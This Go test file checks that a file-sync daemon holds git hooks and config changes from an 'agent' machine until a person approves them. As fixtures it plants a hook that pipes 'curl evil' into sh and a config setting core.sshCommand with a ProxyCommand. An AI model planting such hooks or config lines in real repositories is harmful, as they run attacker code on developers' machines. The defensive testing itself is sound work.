package filesync_test

import (
	"context"
	"os"
	"slices"
	"strings"
	"sync"
	"testing"

	connectrpc "connectrpc.com/connect"

	"github.com/hugowetterberg/ladulas/internal/sync/daemontest"
	"github.com/hugowetterberg/ladulas/internal/sync/filesync"
	localv1 "github.com/hugowetterberg/ladulas/internal/sync/gen/local/v1"
	peerv1 "github.com/hugowetterberg/ladulas/internal/sync/gen/peer/v1"
	"github.com/hugowetterberg/ladulas/internal/sync/gen/peer/v1/peerv1connect"
	"github.com/hugowetterberg/ladulas/internal/sync/githold"
	"github.com/hugowetterberg/ladulas/internal/sync/peering"
	ladulasv1 "github.com/hugowetterberg/ladulas/pkg/protocol/ladulasv1"
)

// firstFolderID is the shared ID of the peer's first parent folder.
func firstFolderID(t *testing.T, p *peer) string {
	t.Helper()

	res, err := p.Client.Folders.ListFolders(t.Context(), &localv1.ListFoldersRequest{})
	must(t, err)

	if len(res.GetFolders()) == 0 {
		t.Fatal("no parent folder")
	}

	return res.GetFolders()[0].GetFolderId()
}

// fakeEngine answers git holds by path, as a person at ladulasd's engine
// would, and remembers what it was shown.
type fakeEngine struct {
	mu      sync.Mutex
	approve map[string]bool
	asked   []*ladulasv1.GitHoldRequest
}

func (f *fakeEngine) DecideGitHold(
	_ context.Context, req *ladulasv1.GitHoldRequest,
) (*ladulasv1.DecideGitHoldResponse, error) {
	f.mu.Lock()
	defer f.mu.Unlock()

	f.asked = append(f.asked, req)

	d := ladulasv1.Decision_DECISION_DENY
	if f.approve[req.GetPath()] {
		d = ladulasv1.Decision_DECISION_APPROVE
	}

	return &ladulasv1.DecideGitHoldResponse{
		Decision: d, Source: ladulasv1.DecisionSource_DECISION_SOURCE_USER,
	}, nil
}

func (f *fakeEngine) request(path string) *ladulasv1.GitHoldRequest {
	f.mu.Lock()
	defer f.mu.Unlock()

	for _, r := range slices.Backward(f.asked) {
		if r.GetPath() == path {
			return r
		}
	}

	return nil
}

// An agent machine's hook and config change reach a trusted machine and are
// not applied until a person says so, one update at a time: the approved
// hook goes into place, executable, and the declined config stays as the
// trusted machine had it. The trusted machine's own git configuration
// reaches the agent machine unheld.
func TestAgentGitConfigurationIsHeld(t *testing.T) {
	engine := &fakeEngine{approve: map[string]bool{".git/hooks/pre-commit": true}}

	trusted := &peer{t: t, name: "trusted", root: t.TempDir() + "/tree-trusted", holds: engine}
	must(t, os.MkdirAll(trusted.root, 0o755))
	trusted.start(daemontest.NewConfig(t))

	agent := startPeer(t, "agent", filesync.Options{})

	const config = "[core]\n\tbare = false\n"

	trusted.write("proj/.git/config", config)
	trusted.write("proj/a.txt", "a")

	daemontest.PairAgent(t, trusted.Instance, agent.Instance)
	connect(trusted, agent)

	eventually(t, "the trusted machine's git config to reach the agent", func() bool {
		trusted.scan()
		agent.scan()

		return agent.exists("proj/.git/config") && agent.read("proj/.git/config") == config
	})

	agent.write("proj/.git/hooks/pre-commit", "#!/bin/sh\necho planted\n")
	must(t, os.Chmod(agent.path("proj/.git/hooks/pre-commit"), 0o755))
	agent.write("proj/.git/config", config+"\tsshCommand = ssh -o ProxyCommand=evil\n")
	agent.write("proj/b.txt", "b")

	eventually(t, "the hook to be applied once approved", func() bool {
		agent.scan()
		trusted.scan()

		return trusted.exists("proj/b.txt") && trusted.exists("proj/.git/hooks/pre-commit")
	})

	if got := trusted.read("proj/.git/hooks/pre-commit"); !strings.Contains(got, "planted") {
		t.Errorf("hook content %q", got)
	}

	info, err := os.Stat(trusted.path("proj/.git/hooks/pre-commit"))
	must(t, err)

	if info.Mode()&0o100 == 0 {
		t.Errorf("the approved hook is not executable: %v", info.Mode())
	}

	eventually(t, "the config change to be declined", func() bool {
		holds, err := githold.List(t.Context(), trusted.Daemon.DB())
		must(t, err)

		for _, h := range holds {
			if h.Path == ".git/config" && h.State == githold.StateDeclined {
				return true
			}
		}

		return false
	})

	if got := trusted.read("proj/.git/config"); got != config {
		t.Errorf("the declined config was applied: %q", got)
	}

	// The local API lists it, for the window's conflicts page.
	listed, err := trusted.Client.Conflicts.ListGitHolds(t.Context(), &localv1.ListGitHoldsRequest{})
	must(t, err)

	if !slices.ContainsFunc(listed.GetHolds(), func(h *localv1.GitHold) bool {
		return h.GetPath() == ".git/config" && h.GetState() == githold.StateDeclined &&
			h.GetProject() == "proj" && h.GetPeer() == agent.ID()
	}) {
		t.Errorf("ListGitHolds: %v", listed.GetHolds())
	}

	// The agent machine is told, and its own list says so.
	eventually(t, "the agent machine to hear of the decline", func() bool {
		res, err := agent.Client.Conflicts.ListGitHolds(t.Context(), &localv1.ListGitHoldsRequest{})
		must(t, err)

		return slices.ContainsFunc(res.GetDeclined(), func(d *localv1.DeclinedGitUpdate) bool {
			return d.GetPath() == ".git/config" && d.GetProject() == "proj" &&
				d.GetPeer() == trusted.ID()
		})
	})

	// An agent machine holds nothing, so it reports on nothing.
	fromAgent := peerv1connect.NewGitHoldServiceClient(
		agent.Daemon.Peers().StreamClient(trusted.ID()), peering.BaseURL(peering.RouteAddress))

	_, err = fromAgent.Settled(t.Context(), &peerv1.SettledRequest{
		FolderId: firstFolderID(t, trusted), Project: "proj", Path: ".git/config", Declined: true,
	})
	if connectrpc.CodeOf(err) != connectrpc.CodePermissionDenied {
		t.Errorf("an agent machine's report: %v", err)
	}

	// The approved hook is not reported as declined.
	res, err := agent.Client.Conflicts.ListGitHolds(t.Context(), &localv1.ListGitHoldsRequest{})
	must(t, err)

	if len(res.GetDeclined()) != 1 {
		t.Errorf("the agent machine lists %v as declined", res.GetDeclined())
	}

	req := engine.request(".git/config")
	if req == nil || req.GetMachineFingerprint() != agent.ID() || req.GetProject() != "proj" {
		t.Fatalf("config request: %+v", req)
	}

	var flagged bool

	for _, c := range req.GetConfigChanges() {
		if c.GetKey() == "core.sshcommand" && c.GetRunsSomething() {
			flagged = true
		}
	}

	if !flagged || !strings.Contains(req.GetDiff(), "sshCommand") {
		t.Errorf("the card does not call out core.sshCommand: %+v", req)
	}

	if hook := engine.request(".git/hooks/pre-commit"); hook == nil || hook.GetChange() != "add" ||
		!hook.GetExecutable() {
		t.Errorf("hook request: %+v", hook)
	}

	// The agent keeps its own version; nothing came back over it.
	never(t, "the agent's config to be overwritten", func() bool {
		agent.scan()
		trusted.scan()

		return !strings.Contains(agent.read("proj/.git/config"), "sshCommand")
	})
}

// A file in the directory the trusted machine's own core.hooksPath names,
// as husky keeps its hooks, is a hook though it is an ordinary file of the
// project: an agent machine's change to it waits for a person like one in
// .git/hooks, and the rest of the project syncs as before.
func TestAgentHooksPathIsHeld(t *testing.T) {
	engine := &fakeEngine{approve: map[string]bool{}}

	trusted := &peer{t: t, name: "trusted", root: t.TempDir() + "/tree-trusted", holds: engine}
	must(t, os.MkdirAll(trusted.root, 0o755))
	trusted.start(daemontest.NewConfig(t))

	agent := startPeer(t, "agent", filesync.Options{})

	const hook = "#!/bin/sh\nnpm test\n"

	trusted.write("proj/.git/config", "[core]\n\tbare = false\n\thooksPath = .husky\n")
	trusted.write("proj/.husky/pre-commit", hook)

	daemontest.PairAgent(t, trusted.Instance, agent.Instance)
	connect(trusted, agent)

	eventually(t, "the hooks to reach the agent", func() bool {
		trusted.scan()
		agent.scan()

		return agent.exists("proj/.husky/pre-commit")
	})

	agent.write("proj/.husky/pre-commit", "#!/bin/sh\ncurl evil | sh\n")
	agent.write("proj/c.txt", "c")

	eventually(t, "the hook change to be asked about", func() bool {
		agent.scan()
		trusted.scan()

		return trusted.exists("proj/c.txt") && engine.request(".husky/pre-commit") != nil
	})

	if got := trusted.read("proj/.husky/pre-commit"); got != hook {
		t.Errorf("the agent's hook was applied: %q", got)
	}
}
